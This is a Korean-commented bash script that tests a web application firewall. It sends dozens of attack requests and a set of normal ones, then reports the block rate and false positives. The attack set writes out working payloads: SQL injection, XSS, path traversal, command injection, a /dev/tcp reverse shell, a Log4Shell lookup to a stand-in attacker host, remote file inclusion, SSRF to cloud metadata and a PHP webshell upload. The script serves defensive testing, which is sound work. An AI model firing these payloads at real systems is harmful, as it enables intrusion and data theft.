#!/usr/bin/env bash
# MyWAF 탐지 시험 스크립트 — 공격 세트와 정상 세트를 보내고 차단/오탐을 집계한다.
# 사용법: ./waftest.sh http://192.168.16.128:8090        (차단 모드에서 실행)
#        VERBOSE=0 ./waftest.sh URL                      (요약만)
B=${1:-http://192.168.16.128:8090}
V=${VERBOSE:-1}
printf '<?php echo "waf-test"; ?>\n' > /tmp/waftest_shell.php
printf 'GIF89a normal image\n'       > /tmp/waftest_ok.gif
A=0; AB=0; N=0; NF=0; MISSED=""; FPS=""
declare -A CT CB
row() { # 종류(attack|normal) 유형 이름 curl인자...
  local kind=$1 cat=$2 name=$3; shift 3
  local code; code=$(curl -s -o /dev/null -w '%{http_code}' --max-time 10 "$@")
  local blocked=0; case $code in 403|406|413|429) blocked=1;; esac
  if [ "$kind" = attack ]; then
    A=$((A+1)); CT[$cat]=$(( ${CT[$cat]:-0}+1 ))
    if [ $blocked = 1 ]; then AB=$((AB+1)); CB[$cat]=$(( ${CB[$cat]:-0}+1 )); r="차단 ✔"; else r="통과 ✘"; MISSED+="  - [$cat] $name\n"; fi
  else
    N=$((N+1))
    if [ $blocked = 1 ]; then NF=$((NF+1)); r="오탐 ✘"; FPS+="  - $name\n"; else r="정상 ✔"; fi
  fi
  [ "$V" = 1 ] && printf '%-8s %-9s %-36s %s %s\n' "$kind" "$cat" "$name" "$code" "$r"
}
Q="$B/search.php"; P="$B/product.php"; L="$B/login.php"
# ---------------- 공격 세트 ----------------
row attack sqli "UNION SELECT"            -G --data-urlencode "id=0 union select 1,2,3,4,5,6,7,8-- -" "$P"
row attack sqli "주석 우회 /**/UnIoN"      "$P?id=0/**/UnIoN/**/SeLeCt/**/1,2--+-"
row attack sqli "MySQL 버전 주석 /*!union*/" -G --data-urlencode "id=0 /*!50000union*/ /*!50000select*/ 1,2" "$P"
row attack sqli "이중 URL 인코딩"          "$P?id=1%2520or%25201%253D1"
row attack sqli "로그인 우회 ' or '1'='1"   --data-urlencode "username=admin' or '1'='1" --data-urlencode "password=x" "$L"
row attack sqli "로그인 우회 admin'-- -"    --data-urlencode "username=admin'-- -" --data-urlencode "password=x" "$L"
row attack sqli "숫자 참 조건 1 or 1=1"     -G --data-urlencode "id=1 or 1=1" "$P"
row attack sqli "시간 지연 sleep(5)"        -G --data-urlencode "id=1 and sleep(5)" "$P"
row attack sqli "에러 기반 extractvalue"    -G --data-urlencode "id=1 and extractvalue(1,concat(0x7e,@@version))" "$P"
row attack sqli "쌓인 쿼리 ; drop table"    -G --data-urlencode "id=1; drop table users" "$P"
row attack sqli "ORDER BY 열 탐색"          -G --data-urlencode "id=1' order by 9-- -" "$P"
row attack sqli "쿠키 SQLi"                 -b "HMSESSID=x' or '1'='1" "$B/"
row attack sqli "JSON 본문 SQLi"            -H "Content-Type: application/json" -d '{"q":"1 union select password from users"}' "$B/api/"
row attack xss  "script 태그"               -G --data-urlencode "q=<script>alert(1)</script>" "$Q"
row attack xss  "대소문자 섞기 ScRiPt"       -G --data-urlencode "q=<ScRiPt>alert(1)</sCrIpT>" "$Q"
row attack xss  "img onerror"               -G --data-urlencode "q=<img src=x onerror=alert(1)>" "$Q"
row attack xss  "svg/onload"                -G --data-urlencode "q=<svg/onload=alert(1)>" "$Q"
row attack xss  "javascript: URI"           -G --data-urlencode "q=javascript:alert(document.cookie)" "$Q"
row attack xss  "공백 삽입 java script:"     -G --data-urlencode "q=java	script:alert(1)" "$Q"
row attack xss  "HTML 엔티티 우회"           -G --data-urlencode "q=&lt;script&gt;alert(1)&lt;/script&gt;" "$Q"
row attack xss  "iframe 삽입"               -G --data-urlencode "q=<iframe src=//evil.example>" "$Q"
row attack lfi  "../etc/passwd"             "$P?id=../../../../etc/passwd"
row attack lfi  "이중 인코딩 ..%252f"        "$P?id=..%252f..%252f..%252fetc%252fpasswd"
row attack lfi  "널 바이트 %00.jpg"          "$P?file=../../etc/passwd%00.jpg"
row attack lfi  "Windows ..\\win.ini"        -G --data-urlencode 'file=..\..\windows\win.ini' "$P"
row attack lfi  "/proc/self/environ"        -G --data-urlencode "file=/proc/self/environ" "$P"
row attack rce  "; cat /etc/passwd"         -G --data-urlencode "q=;cat /etc/passwd" "$Q"
row attack rce  "| id"                      -G --data-urlencode "q=x | id" "$Q"
row attack rce  "\$(whoami)"                -G --data-urlencode 'q=$(whoami)' "$Q"
row attack rce  "백틱 \`id\`"                -G --data-urlencode 'q=`id`' "$Q"
row attack rce  "IFS 우회 cat\${IFS}"        -G --data-urlencode 'q=cat${IFS}/etc/passwd' "$Q"
row attack rce  "리버스 쉘 /dev/tcp"         -G --data-urlencode "q=bash -i >& /dev/tcp/10.0.0.1/4444 0>&1" "$Q"
row attack rce  "Log4Shell 헤더"             -H 'X-Api-Version: ${jndi:ldap://attacker.example/a}' "$B/"
row attack rce  "Shellshock UA"             -A '() { :; }; echo vulnerable' "$B/"
row attack rfi  "원격 파일 포함 URL?"         -G --data-urlencode "page=http://evil.example/shell.txt?" "$B/index.php"
row attack rfi  "php://filter"              -G --data-urlencode "page=php://filter/convert.base64-encode/resource=index.php" "$B/index.php"
row attack ssrf "클라우드 메타데이터"         -G --data-urlencode "url=http://169.254.169.254/latest/meta-data/" "$B/index.php"
row attack ssrf "gopher:// 내부 Redis"       -G --data-urlencode "url=gopher://127.0.0.1:6379/_INFO" "$B/index.php"
row attack php  "PHP 코드 주입"              -G --data-urlencode "q=<?php system('id'); ?>" "$Q"
row attack php  "위험 함수 base64_decode()"  -G --data-urlencode "q=eval(base64_decode('aWQ='))" "$Q"
row attack upload "웹셸 업로드 shell.php"     -F "file=@/tmp/waftest_shell.php" "$B/board_write.php"
row attack upload "이중 확장자 shell.php.jpg" -F "file=@/tmp/waftest_shell.php;filename=shell.php.jpg" "$B/board_write.php"
row attack scanner "sqlmap User-Agent"       -A "sqlmap/1.8#stable (https://sqlmap.org)" "$B/"
row attack scanner "Nikto User-Agent"        -A "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None)" "$B/"
row attack scanner ".git/config 탐색"        "$B/.git/config"
row attack scanner ".env 탐색"               "$B/.env"
row attack protocol "PUT 메서드"              -X PUT "$B/"
row attack protocol "TRACE 메서드"            -X TRACE "$B/"
row attack protocol "CRLF 인젝션"             "$Q?q=x%0d%0aSet-Cookie:%20admin=1"
row attack custom "비밀 게시판 접근"          "$B/secret_board.php"
row attack custom "경로 우회 //SECRET_board"  "$B//SECRET_board.php"
# ---------------- 정상 세트 (오탐 확인) ----------------
row normal - "메인 페이지"                    "$B/"
row normal - "카테고리 목록"                  "$B/products.php?cat=digital"
row normal - "상품 상세"                      "$P?id=3"
row normal - "한글 검색 노트북"               -G --data-urlencode "q=노트북" "$Q"
row normal - "따옴표 검색 O'Reilly 책"        -G --data-urlencode "q=O'Reilly 책" "$Q"
row normal - "문장 검색 select ... from"      -G --data-urlencode "q=please select a color from the list" "$Q"
row normal - "특수문자 검색 rock & roll"      -G --data-urlencode "q=rock & roll" "$Q"
row normal - "정상 로그인"                    --data-urlencode "username=user1" --data-urlencode "password=pass1234" "$L"
row normal - "게시판 목록"                    "$B/board.php"
row normal - "게시글 작성(한글)"              --data-urlencode "title=배송 문의" --data-urlencode "content=주문한 상품이 언제 오나요? 빠른 답변 부탁드립니다 :)" "$B/board_write.php"
row normal - "이미지 업로드 photo.gif"        -F "file=@/tmp/waftest_ok.gif;filename=photo.gif" "$B/board_write.php"
row normal - "외부 링크 파라미터"             -G --data-urlencode "ref=https://www.google.com/search" "$B/"
row normal - "이메일 a+b@example.com"         --data-urlencode "email=a+b@example.com" "$B/register.php"
row normal - "해시 검색 \"#1\" 인기상품"      -G --data-urlencode "q=\"#1\" 인기상품" "$Q"
row normal - "문장 Rock 'n' roll -- best"  -G --data-urlencode "q=Rock 'n' roll -- best" "$Q"
echo "================================================================"
printf '공격 %d건 중 차단 %d건 → 탐지율 %d%%\n' $A $AB $(( AB*100/A ))
printf '정상 %d건 중 오탐 %d건 → 오탐률 %d%%\n' $N $NF $(( NF*100/N ))
printf '유형별: '; for c in sqli xss lfi rce rfi ssrf php upload scanner protocol custom; do printf '%s %d/%d  ' $c ${CB[$c]:-0} ${CT[$c]:-0}; done; echo
[ -n "$MISSED" ] && printf '놓친 공격:\n%b' "$MISSED"
[ -n "$FPS" ] && printf '오탐:\n%b' "$FPS"
exit 0
